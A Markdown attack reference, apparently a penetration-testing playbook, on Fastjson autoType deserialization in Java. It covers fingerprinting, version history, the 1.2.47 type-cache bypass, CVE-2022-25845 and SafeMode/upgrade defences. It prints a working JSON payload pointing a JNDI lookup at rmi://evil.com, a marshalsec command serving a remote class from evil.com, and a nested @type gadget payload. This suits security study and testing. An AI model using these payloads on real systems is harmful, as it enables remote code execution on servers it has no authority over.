# Fastjson autoType attacks (Java)

Use when the target is Java and JSON input is parsed with Alibaba Fastjson
(`com.alibaba.fastjson`), a high-performance JSON parser widely embedded in
enterprise stacks ([vulhub](https://github.com/vulhub/vulhub/tree/master/fastjson)).

## Fingerprint

- Request bodies using Fastjson's polymorphic key `@type`, or app errors echoing
  `com.alibaba.fastjson.*` class names / parse messages.
- Candidate — pin the exact version from error messages, dependency manifests,
  or `META-INF/maven` artifacts before choosing a bypass.

## How autoType works

Fastjson can instantiate the class named by a JSON `@type` field. AutoType is
disabled by default, but the `checkAutoType` allow/deny machinery has been
bypassed repeatedly; the risky pattern is passing user-controlled JSON to
`JSON.parse` / `JSON.parseObject` without a target class
([JFrog analysis](https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/)).

## Version timeline (candidate — verify against target version)

| Version | Protection | What broke |
|---|---|---|
| ≤ 1.2.24 | No deserialization whitelist (added after 1.2.24, [vulhub](https://github.com/vulhub/vulhub/tree/master/fastjson/1.2.47-rce)) | Pre-whitelist era: `@type` handling unguarded |
| < 1.2.48 | Whitelist / `checkAutoType` | Type-cache poisoning via `java.lang.Class` (1.2.47 technique, below) |
| ≤ 1.2.80 | `checkAutoType` + denylist | CVE-2022-25845: `Throwable`-subclass bypass (below); fixed in 1.2.83 |

Sources: [vulhub 1.2.47-rce](https://github.com/vulhub/vulhub/tree/master/fastjson/1.2.47-rce),
[JFrog CVE-2022-25845](https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/).

## 1.2.47 cache bypass (< 1.2.48)

The first object deserializes `com.sun.rowset.JdbcRowSetImpl` as a
`java.lang.Class`, seeding it into the internal type cache; the second object
then passes `checkAutoType` and triggers a JNDI lookup
([vulhub](https://github.com/vulhub/vulhub/tree/master/fastjson/1.2.47-rce)):

```json
{
    "a": { "@type": "java.lang.Class", "val": "com.sun.rowset.JdbcRowSetImpl" },
    "b": {
        "@type": "com.sun.rowset.JdbcRowSetImpl",
        "dataSourceName": "rmi://evil.com:9999/Exploit",
        "autoCommit": true
    }
}
```

Serve a reference with [marshalsec](https://github.com/mbechler/marshalsec):

```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.RMIRefServer "http://evil.com/#TouchFile" 9999
```

Notes:

- The `dataSourceName` lookup is also an OOB/DNS detection signal even when code
  execution fails.
- Remote class loading requires the JDK to allow it
  (`com.sun.jndi.rmi.object.trustURLCodebase`); the vulhub demo runs
  `openjdk:8u102`, which is unrestricted. Newer JDKs restrict this — verify
  against the target JDK and fall back to classpath-local gadgets.

## CVE-2022-25845 (≤ 1.2.80, fixed in 1.2.83)

`ThrowableDeserializer` calls `checkAutoType` with `expectClass =
Throwable.class`, so any class extending `Exception`/`Throwable` can be
instantiated and its setters invoked through a nested `@type`
([JFrog](https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/)):

```json
{ "x": { "@type": "java.lang.Exception", "@type": "com.example.Gadget" } }
```

Real-world impact is limited: RCE needs a target-specific `Throwable` subclass
with a dangerous setter. The only known public gadget (Selenium's
`org.openqa.selenium.WebDriverException`) leaks system information via `$ref` —
low impact ([JFrog](https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/)).
Treat this as a fingerprinting/OOB vector unless code review finds a custom gadget.

## Defense awareness

- Upgrade to Fastjson ≥ 1.2.83 (or Fastjson2).
- SafeMode disables autoType entirely — any of:
  `-Dfastjson.parser.safeMode=true` JVM flag, `fastjson.parser.safeMode=true`
  property, or `ParserConfig.getGlobalInstance().setSafeMode(true)`
  ([JFrog](https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/)).

## Sources

- [vulhub fastjson 1.2.47-rce](https://github.com/vulhub/vulhub/tree/master/fastjson/1.2.47-rce)
- [JFrog: CVE-2022-25845 analysis](https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/)
- [alibaba/fastjson](https://github.com/alibaba/fastjson)
